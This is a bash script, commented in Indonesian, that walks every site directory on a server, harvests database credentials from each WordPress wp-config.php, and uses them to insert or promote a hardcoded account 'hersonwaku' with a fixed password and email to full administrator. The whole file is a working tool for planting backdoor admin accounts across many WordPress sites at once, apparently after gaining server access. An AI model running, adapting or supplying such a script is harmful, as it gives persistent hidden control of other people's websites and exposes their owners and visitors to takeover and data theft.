#!/bin/bash

# Loop untuk setiap folder domain di /var/www
for domain_dir in /www/sites/*/; do
    config_file="${domain_dir}web/wp-config.php"
    
    if [ -f "$config_file" ]; then
        echo "=================================================="
        echo "Memproses domain: $domain_dir"

        # 1. Ekstraksi kredensial database
        DB_NAME=$(grep -E "(['\"])DB_NAME\1" "$config_file" | head -n 1 | cut -d "'" -f 4)
        [ -z "$DB_NAME" ] && DB_NAME=$(grep -E "(['\"])DB_NAME\1" "$config_file" | head -n 1 | cut -d '"' -f 4)

        DB_USER=$(grep -E "(['\"])DB_USER\1" "$config_file" | head -n 1 | cut -d "'" -f 4)
        [ -z "$DB_USER" ] && DB_USER=$(grep -E "(['\"])DB_USER\1" "$config_file" | head -n 1 | cut -d '"' -f 4)

        DB_PASS=$(grep -E "(['\"])DB_PASSWORD\1" "$config_file" | head -n 1 | cut -d "'" -f 4)
        [ -z "$DB_PASS" ] && DB_PASS=$(grep -E "(['\"])DB_PASSWORD\1" "$config_file" | head -n 1 | cut -d '"' -f 4)

        DB_HOST=$(grep -E "(['\"])DB_HOST\1" "$config_file" | head -n 1 | cut -d "'" -f 4)
        [ -z "$DB_HOST" ] && DB_HOST=$(grep -E "(['\"])DB_HOST\1" "$config_file" | head -n 1 | cut -d '"' -f 4)

        # 2. Ekstraksi prefix tabel secara dinamis dari wp-config.php
        DB_PREFIX=$(grep -E "\\\$table_prefix\s*=" "$config_file" | head -n 1 | cut -d "'" -f 2)
        [ -z "$DB_PREFIX" ] && DB_PREFIX=$(grep -E "\\\$table_prefix\s*=" "$config_file" | head -n 1 | cut -d '"' -f 2)
        [ -z "$DB_PREFIX" ] && DB_PREFIX="wp_"

        # Pisahkan host dan port jika ada
        IFS=':' read -r DB_HOST_NAME DB_PORT <<< "$DB_HOST"
        [ -z "$DB_HOST_NAME" ] && DB_HOST_NAME="localhost"
        
        MYSQL_PORT_ARG=""
        [ ! -z "$DB_PORT" ] && MYSQL_PORT_ARG="-P $DB_PORT"

        if [ -z "$DB_NAME" ] || [ -z "$DB_USER" ]; then
            echo "[-] Gagal membaca konfigurasi database dari $config_file"
            continue
        fi

        echo "[+] Database: $DB_NAME | User: $DB_USER | Prefix: $DB_PREFIX"

        USERS_TABLE="${DB_PREFIX}users"
        USERMETA_TABLE="${DB_PREFIX}usermeta"

        # 3. Cek apakah tabel users ada di database
        TABLE_CHECK=$(mysql -h "$DB_HOST_NAME" $MYSQL_PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" -se "SHOW TABLES LIKE '$USERS_TABLE';" 2>/dev/null)

        if [ "$TABLE_CHECK" != "$USERS_TABLE" ]; then
            echo "[-] Tabel $USERS_TABLE tidak ditemukan di database $DB_NAME. Lewati."
            continue
        fi

        # 4. Cek apakah user 'hersonwaku' sudah ada
        USER_ID=$(mysql -h "$DB_HOST_NAME" $MYSQL_PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" -se "SELECT ID FROM $USERS_TABLE WHERE user_login='hersonwaku';" 2>/dev/null)

        if [ ! -z "$USER_ID" ]; then
            echo "[!] User 'hersonwaku' sudah ada (ID: $USER_ID). Memperbarui role menjadi administrator..."
        else
            echo "[+] Menambahkan user 'hersonwaku' ke database..."
            mysql -h "$DB_HOST_NAME" $MYSQL_PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" -e "
            INSERT INTO $USERS_TABLE (user_login, user_pass, user_nicename, user_email, user_registered, user_status, display_name) 
            VALUES ('hersonwaku', MD5('kmzwa8awaa1a'), 'hersonwaku', 'hersonwaku711@gmail.com', NOW(), 0, 'hersonwaku');
            " 2>/dev/null

            USER_ID=$(mysql -h "$DB_HOST_NAME" $MYSQL_PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" -se "SELECT ID FROM $USERS_TABLE WHERE user_login='hersonwaku';" 2>/dev/null)
            echo "[+] User berhasil ditambahkan dengan ID: $USER_ID"
        fi

        # 5. Set role menjadi administrator di tabel usermeta menggunakan prefix yang sesuai
        CAPS_KEY="${DB_PREFIX}capabilities"
        LEVEL_KEY="${DB_PREFIX}user_level"

        META_CHECK=$(mysql -h "$DB_HOST_NAME" $MYSQL_PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" -se "SELECT COUNT(*) FROM $USERMETA_TABLE WHERE user_id='$USER_ID' AND meta_key='$CAPS_KEY';" 2>/dev/null)

        if [ "$META_CHECK" -gt 0 ]; then
            mysql -h "$DB_HOST_NAME" $MYSQL_PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" -e "
            UPDATE $USERMETA_TABLE SET meta_value='a:1:{s:13:\"administrator\";b:1;}' WHERE user_id='$USER_ID' AND meta_key='$CAPS_KEY';
            UPDATE $USERMETA_TABLE SET meta_value='10' WHERE user_id='$USER_ID' AND meta_key='$LEVEL_KEY';
            " 2>/dev/null
        else
            mysql -h "$DB_HOST_NAME" $MYSQL_PORT_ARG -u "$DB_USER" -p"$DB_PASS" -D "$DB_NAME" -e "
            INSERT INTO $USERMETA_TABLE (user_id, meta_key, meta_value) VALUES ('$USER_ID', '$CAPS_KEY', 'a:1:{s:13:\"administrator\";b:1;}');
            INSERT INTO $USERMETA_TABLE (user_id, meta_key, meta_value) VALUES ('$USER_ID', '$LEVEL_KEY', '10');
            " 2>/dev/null
        fi

        echo "[SUKSES] Akun hersonwaku berhasil di-set sebagai administrator pada database $DB_NAME (Prefix: $DB_PREFIX)."
    fi
done

echo "=================================================="
echo "Semua proses selesai!"
